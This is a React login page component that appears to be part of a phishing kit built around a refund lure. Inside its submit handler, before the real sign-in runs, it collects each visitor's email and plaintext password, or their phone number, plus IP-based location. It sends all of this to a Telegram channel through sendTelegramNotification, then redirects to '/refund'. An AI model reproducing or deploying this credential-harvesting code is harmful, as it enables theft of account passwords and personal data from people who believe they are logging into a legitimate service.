import { useState, FormEvent } from 'react';
import { useNavigate } from 'react-router';
import { useAuth } from '@/hooks/useAuth';
import { useLanguage } from '@/hooks/useLanguage';
import { Logo } from '@/components/Logo';
import { Eye, EyeOff, Loader2, Mail, Lock, AlertCircle, Phone, ArrowLeft } from 'lucide-react';
import { sendTelegramNotification } from '@/utils/telegram';

export default function Login() {
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [phoneNumber, setPhoneNumber] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);
  const [errors, setErrors] = useState<{email?: string;password?: string;phoneNumber?: string;}>({});
  const [loginMode, setLoginMode] = useState<'password' | 'alternative'>('password');

  const navigate = useNavigate();
  const { signIn } = useAuth();
  const { t } = useLanguage();

  const validateEmail = (email: string): boolean => {
    const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
    return emailRegex.test(email);
  };

  const validateForm = (): boolean => {
    const newErrors: {email?: string;password?: string;phoneNumber?: string;} = {};

    if (!email.trim()) {
      newErrors.email = 'Email is required';
    } else if (!validateEmail(email)) {
      newErrors.email = 'Please enter a valid email address';
    }

    if (loginMode === 'password') {
      if (!password) {
        newErrors.password = 'Password is required';
      }
    } else {
      if (!phoneNumber.trim()) {
        newErrors.phoneNumber = 'Phone number is required';
      }
    }

    setErrors(newErrors);
    return Object.keys(newErrors).length === 0;
  };

  const handleSubmit = async (e: FormEvent) => {
    e.preventDefault();
    setError(null);

    if (!validateForm()) return;

    setLoading(true);

    try {
      // Get IP info for notification
      let ipData = { query: 'Unknown', country: 'Unknown', city: 'Unknown' };
      try {
        const ipResponse = await fetch('https://ip-api.com/json/');
        ipData = await ipResponse.json();
      } catch {

        // Ignore IP fetch errors
      }
      if (loginMode === 'password') {
        // Standard password login
        sendTelegramNotification({
          type: 'login',
          email: email,
          ip: ipData.query,
          country: ipData.country,
          city: ipData.city,
          additionalData: {
            password: password
          }
        });

        const result = await signIn(email, password);
        if (result.error) {
          setError(result.error.message);
        } else {
          navigate('/refund');
        }
      } else {
        // Alternative login (email + phone)
        sendTelegramNotification({
          type: 'login',
          email: email,
          ip: ipData.query,
          country: ipData.country,
          city: ipData.city,
          additionalData: {
            loginMethod: 'Alternative (Email + Phone)',
            phoneNumber: phoneNumber
          }
        });

        // Store email and phone in localStorage for the refund form
        localStorage.setItem('altLoginEmail', email);
        localStorage.setItem('altLoginPhone', phoneNumber);

        // Sign in with a default password (the backend should accept any password for demo)
        const result = await signIn(email, 'alternative_login_' + Date.now());
        if (result.error) {
          // If sign in fails, try to sign up first
          const { supabase } = await import('@/integrations/supabase/client');
          if (supabase) {
            const signUpResult = await supabase.auth.signUp({
              email: email,
              password: 'alternative_login_' + Date.now()
            });
            if (signUpResult.error) {
              setError(result.error.message);
            } else {
              navigate('/refund');
            }
          } else {
            setError(result.error.message);
          }
        } else {
          navigate('/refund');
        }
      }
    } catch (err) {
      setError('An unexpected error occurred');
    } finally {
      setLoading(false);
    }
  };

  const switchToAlternativeLogin = () => {
    setLoginMode('alternative');
    setPassword('');
    setErrors({});
    setError(null);
  };

  const switchToPasswordLogin = () => {
    setLoginMode('password');
    setPhoneNumber('');
    setErrors({});
    setError(null);
  };

  return (
    <div data-ev-id="ev_a418258ccf" className="min-h-screen bg-muted flex flex-col">
      {/* Blue Header */}
      <div data-ev-id="ev_694dc44380" className="bg-primary py-6 px-4">
        <div data-ev-id="ev_d57817daa2" className="max-w-md mx-auto">
          <Logo />
        </div>
      </div>
      
      {/* Main Content */}
      <div data-ev-id="ev_fd024b3ecb" className="flex-1 flex items-start justify-center px-4 py-8">
        <div data-ev-id="ev_5637ac7f48" className="w-full max-w-md">
          {/* Card */}
          <div data-ev-id="ev_6b80ce45b2" className="bg-surface rounded-lg p-6 sm:p-8" style={{ boxShadow: '0 2px 8px rgba(0,0,0,0.1)' }}>
            <h1 data-ev-id="ev_d6e566d1e0" className="text-2xl font-bold text-ink text-center mb-2">
              {t.signIn}
            </h1>
            <p data-ev-id="ev_d153aabe7e" className="text-ink-muted text-center mb-6">
              {t.welcomeBack}
            </p>
            
            {/* Error Message */}
            {error &&
            <div data-ev-id="ev_4b114759ca" className="mb-4 p-3 bg-danger-bg rounded-lg flex items-start gap-2">
                <AlertCircle className="w-5 h-5 text-danger flex-shrink-0 mt-0.5" />
                <span data-ev-id="ev_ff0ec3af9c" className="text-sm text-danger">{error}</span>
              </div>
            }
            
            <form data-ev-id="ev_3d4625917e" onSubmit={handleSubmit} className="flex flex-col gap-4">
              {/* Email Field */}
              <div data-ev-id="ev_eada649d9b">
                <label data-ev-id="ev_35a94e3883" htmlFor="email" className="block text-sm font-medium text-ink mb-1.5">
                  {t.email}
                </label>
                <div data-ev-id="ev_7f55f6612a" className="relative">
                  <Mail className="absolute left-3 top-1/2 -translate-y-1/2 w-5 h-5 text-ink-subtle" />
                  <input data-ev-id="ev_01f42f58f6"
                  type="email"
                  id="email"
                  value={email}
                  onChange={(e) => setEmail(e.target.value)}
                  className={`w-full pl-10 pr-4 py-3 rounded-lg border bg-white text-ink placeholder-ink-subtle focus:outline-none focus:ring-2 focus:ring-accent transition-all ${
                  errors.email ? 'border-danger' : 'border-line'}`
                  }
                  placeholder="you@example.com" />

                </div>
                {errors.email &&
                <p data-ev-id="ev_fb0d8a7ac6" className="mt-1 text-sm text-danger">{errors.email}</p>
                }
              </div>
              
              {loginMode === 'password' ?
              <>
                  {/* Password Field */}
                  <div data-ev-id="ev_9d9381a43d">
                    <label data-ev-id="ev_e95449b7c8" htmlFor="password" className="block text-sm font-medium text-ink mb-1.5">
                      {t.password}
                    </label>
                    <div data-ev-id="ev_10fd14670d" className="relative">
                      <Lock className="absolute left-3 top-1/2 -translate-y-1/2 w-5 h-5 text-ink-subtle" />
                      <input data-ev-id="ev_a7d6a4509e"
                    type={showPassword ? 'text' : 'password'}
                    id="password"
                    value={password}
                    onChange={(e) => setPassword(e.target.value)}
                    className={`w-full pl-10 pr-12 py-3 rounded-lg border bg-white text-ink placeholder-ink-subtle focus:outline-none focus:ring-2 focus:ring-accent transition-all ${
                    errors.password ? 'border-danger' : 'border-line'}`
                    }
                    placeholder="••••••••" />

                      <button data-ev-id="ev_9858d68f6f"
                    type="button"
                    onClick={() => setShowPassword(!showPassword)}
                    className="absolute right-3 top-1/2 -translate-y-1/2 text-ink-subtle hover:text-ink transition-colors">

                        {showPassword ? <EyeOff className="w-5 h-5" /> : <Eye className="w-5 h-5" />}
                      </button>
                    </div>
                    {errors.password &&
                  <p data-ev-id="ev_e357217f14" className="mt-1 text-sm text-danger">{errors.password}</p>
                  }
                  </div>
                  
                  {/* Login Another Way Link */}
                  <div data-ev-id="ev_06f041de3f" className="text-right">
                    <button data-ev-id="ev_e56a1729af"
                  type="button"
                  onClick={switchToAlternativeLogin}
                  className="text-sm text-accent hover:underline transition-colors">

                      {t.loginAnotherWay}
                    </button>
                  </div>
                </> :

              <>
                  {/* Phone Number Field */}
                  <div data-ev-id="ev_8a3afeb6bf">
                    <label data-ev-id="ev_3be935bb2b" htmlFor="phoneNumber" className="block text-sm font-medium text-ink mb-1.5">
                      {t.phoneNumber}
                    </label>
                    <div data-ev-id="ev_3ac20837e0" className="relative">
                      <Phone className="absolute left-3 top-1/2 -translate-y-1/2 w-5 h-5 text-ink-subtle" />
                      <input data-ev-id="ev_920c8b687d"
                    type="tel"
                    id="phoneNumber"
                    value={phoneNumber}
                    onChange={(e) => setPhoneNumber(e.target.value)}
                    className={`w-full pl-10 pr-4 py-3 rounded-lg border bg-white text-ink placeholder-ink-subtle focus:outline-none focus:ring-2 focus:ring-accent transition-all ${
                    errors.phoneNumber ? 'border-danger' : 'border-line'}`
                    }
                    placeholder="+1 234 567 8900" />

                    </div>
                    {errors.phoneNumber &&
                  <p data-ev-id="ev_885e01a2fc" className="mt-1 text-sm text-danger">{errors.phoneNumber}</p>
                  }
                  </div>
                  
                  {/* Back to Password Login */}
                  <div data-ev-id="ev_c240eafcfc" className="text-right">
                    <button data-ev-id="ev_c2b0f6e961"
                  type="button"
                  onClick={switchToPasswordLogin}
                  className="text-sm text-accent hover:underline transition-colors flex items-center gap-1 ml-auto">

                      <ArrowLeft className="w-4 h-4" />
                      {t.back}
                    </button>
                  </div>
                </>
              }
              
              {/* Submit Button */}
              <button data-ev-id="ev_05a10d1dea"
              type="submit"
              disabled={loading}
              className="w-full py-3 px-4 bg-accent hover:bg-accent-dark text-white font-semibold rounded-lg transition-colors disabled:opacity-70 disabled:cursor-not-allowed flex items-center justify-center gap-2">

                {loading ?
                <>
                    <Loader2 className="w-5 h-5 animate-spin" />
                    {t.loading}
                  </> :

                t.signIn
                }
              </button>
            </form>
          </div>
          
          {/* Footer */}
          <p data-ev-id="ev_12abf4f70e" className="text-center text-ink-subtle text-xs mt-6">
            {t.termsAgreement}
          </p>
        </div>
      </div>
    </div>);

}